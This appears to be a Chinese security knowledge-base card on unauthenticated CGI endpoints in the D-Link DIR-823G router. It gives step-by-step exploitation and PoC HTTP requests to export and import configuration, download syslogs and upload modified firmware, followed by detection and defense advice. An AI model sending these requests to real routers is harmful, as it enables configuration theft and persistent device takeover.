---
id: iot-dlink-dir823g-cgibin-unauth-settings-syslog-firmware
title: D-Link DIR-823G /cgi-bin 敏感 CGI 无鉴权：未授权导出/导入配置、下载 syslog、上传固件
type: scenario
domain: iot
path: iot
technique: dlink-dir823g-cgibin-unauth-settings-syslog-firmware
tags:
- iot
- router
- dlink
- cgi-bin
- goahead
- unauthenticated
- config-export
- config-import
- syslog
- firmware-upload
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1423
  verified_at: '2026-12-20T12:38:49+08:00'
  notes: '已对照原文全文与 img06-10 核对：web_mtn/cgi-bin 下 ExportSettings.sh、upload_settings.cgi、GetDownLoadSyslog.sh、upload_firmware.cgi 四个 CGI 无鉴权直接访问；img07 导出 backup.dat（COMPCS 开头）、img08 uploadConfigFile 导入 backup.dat 返回 Backup.html?UpdateResult=SUCCESS、img09 syslog.tar.gz 含 /var/log/messages（Linux 2.6.32.70 / BusyBox v1.13.4）、img10 uploadConfigFile 上传 DIR823GA1_FW102B03.bin 返回 FirmwareUpdate.html?UpdateResult=SUCCESS，均与卡一致；Server: GoAhead-Webs/2.1.8 见 img08/10。未验证点：未实际请求设备；其他固件版本未验证；原文未给受影响版本区间，未设 affected_versions。'
url: /docs/iot/iot-dlink-dir823g-cgibin-unauth-settings-syslog-firmware/
draft: false
kb_aliases:
- ExportSettings.sh 未授权
- upload_settings.cgi 未授权
- GetDownLoadSyslog.sh 未授权
- upload_firmware.cgi 未授权
- DIR-823G 配置导出
- DIR-823G 固件上传
- cgi-bin 敏感接口无鉴权
---

## 一句话结论

D-Link DIR-823G 的 goahead Web 服务把 `/cgi-bin/` 下的多个敏感 CGI 直接暴露且不做任何登录/鉴权校验：`ExportSettings.sh` 免登录导出配置备份（信息泄露）、`upload_settings.cgi` 免登录导入配置（篡改配置）、`GetDownLoadSyslog.sh` 免登录下载系统日志（泄露内核/启动信息）、`upload_firmware.cgi` 免登录上传固件（可刷入改版固件持久化/接管）。

## 原理

- goahead 通过 `websUrlHandlerDefine(T("/cgi-bin"), NULL, 0, websCgiHandler, 0)` 把 `/cgi-bin` 前缀交给 `websCgiHandler`，直接执行 Web 目录 `web_mtn/cgi-bin` 下的 CGI 脚本；响应头 `Server: GoAhead-Webs/2.1.8` 可确认服务端为 goahead。
- 这些 CGI 脚本自身没有校验 session/cookie/token——鉴权只停留在前端页面/JS 流程里，而不是接口层；因此未登录用 Burp/curl 直接请求也能得到完整响应。
- 四个接口各不相同：
  - `ExportSettings.sh`：GET 即返回 `application/octet-stream`，`Content-Disposition: attachment; filename="D-Link-DIR-823G-20160218-backup.dat"`，内容为路由器配置备份（原文未展开格式，内容首部为 `COMPCS` 的二进制/加扰数据）。
  - `upload_settings.cgi`：POST multipart，字段名 `uploadConfigFile` 承载配置备份文件；成功返回 HTML 页 `Import Settings`（JS 跳 `Backup.html?UpdateResult=SUCCESS`）。
  - `GetDownLoadSyslog.sh`：GET 返回 `attachment; filename="D-Link-DIR-823G-20160218-syslog.tar.gz"`，内含 `/var/log/messages*` 等启动日志（可见内核版本、BusyBox 版本、启动过程）。
  - `upload_firmware.cgi`：POST multipart（字段同样是 `uploadConfigFile`），filename 为固件 `DIR823GA1_FW102B03.bin`；成功返回 `FirmwareUpdate.html?UpdateResult=SUCCESS`。

## 触发条件

- 目标为 D-Link DIR-823G（本文固件 DIR823GA1_FW102B03 / 1.02B03；其他版本需实测），Web 管理端口可达（LAN 侧默认，或 WAN 侧管理未关闭）。
- `/cgi-bin/` 下这些脚本存在且未在脚本层做鉴权（原样固件默认满足）。

## 利用步骤

1. 备份并导出配置：对 `/cgi-bin/ExportSettings.sh` 发 GET，得到 `D-Link-DIR-823G-20160218-backup.dat`。
2. 修改配置后导入：把改好的备份作为 multipart 字段 `uploadConfigFile` POST 到 `/cgi-bin/upload_settings.cgi`，响应 `UpdateResult=SUCCESS`。
3. 拉取系统日志：GET `/cgi-bin/GetDownLoadSyslog.sh`，下载 `syslog.tar.gz` 查看 `/var/log/messages`（内核版本、启动信息、可能的敏感记录）。
4. 上传固件：把改版固件作为 multipart 字段 `uploadConfigFile` POST 到 `/cgi-bin/upload_firmware.cgi`，响应 `UpdateResult=SUCCESS` 即进入升级流程。

## PoC

```http
GET /cgi-bin/ExportSettings.sh HTTP/1.1
Host: 192.168.0.1
```
```text
HTTP/1.0 200 OK
Content-type: application/octet-stream
Content-Disposition: attachment; filename="D-Link-DIR-823G-20160218-backup.dat"
```

```http
POST /cgi-bin/upload_settings.cgi HTTP/1.1
Host: 192.168.0.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="uploadConfigFile"; filename="D-Link-DIR-823G-20160218-backup.dat"
Content-Type: application/octet-stream

<修改后的配置备份内容>
------WebKitFormBoundary--
```
```text
HTTP/1.0 200 OK
... Import Settings ...
window.setTimeout("location.href='http://192.168.0.1/Backup.html?UpdateResult=SUCCESS'", 0);
```

```http
GET /cgi-bin/GetDownLoadSyslog.sh HTTP/1.1
Host: 192.168.0.1
```
```text
HTTP/1.0 200 OK
Content-Disposition: attachment; filename="D-Link-DIR-823G-20160218-syslog.tar.gz"
（解包后 /var/log/messages：Linux version ... MIPS 24Kc / BusyBox v1.13.4 ...）
```

```http
POST /cgi-bin/upload_firmware.cgi HTTP/1.1
Host: 192.168.0.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="uploadConfigFile"; filename="DIR823GA1_FW102B03.bin"
Content-Type: application/octet-stream

<固件二进制内容>
------WebKitFormBoundary--
```
```text
HTTP/1.0 200 OK
... location.href='http://192.168.0.1/FirmwareUpdate.html?UpdateResult=SUCCESS' ...
```

## 变体与关联

- 变体：同一固件 `web_mtn/cgi-bin` 下其他脚本同样可按"逐个免登录请求"的方式筛；字段名 `uploadConfigFile` 在 settings 与 firmware 两个接口共用，改包时注意。
- 关联：同固件 goahead `/HNAP1` 的未授权接口与命令注入见 [[iot-dlink-dir823g-cve-2019-7298-hnap1-echo-system-command-injection]]、[[iot-dlink-dir823g-cve-2019-7297-hnap-getnetworktomographyresult-address-ping-command-injection]]；固件拆包/仿真/攻击面枚举方法见 [[code-analysis-reverse-firmware-httpd-conf-preauth-cgi-surface]]。
- 边界：若固件更新增加签名校验，`upload_firmware.cgi` 上传改版固件会被拒；配置备份若是加扰格式，导入需保持格式一致；WAN 侧管理关闭时需先进入 LAN 或借助其他入口。

## 检测与防御

- 防御：鉴权下沉到每个 CGI 脚本（校验已登录 session/token），仅开放登录相关白名单接口；固件上传必须数字签名校验；关闭 WAN 侧管理；配置导出要求二次确认与管理员会话。
- 检测：HTTP 日志中对 `/cgi-bin/ExportSettings.sh`、`upload_settings.cgi`、`GetDownLoadSyslog.sh`、`upload_firmware.cgi` 的未带会话请求；短时间内的导出→导入→固件上传序列；`UpdateResult=SUCCESS` 的异常来源 IP。
- 响应：升级已修复固件；轮换管理员口令与 Wi-Fi 密钥（配置备份可能已泄露）；检查是否被刷入改版固件。
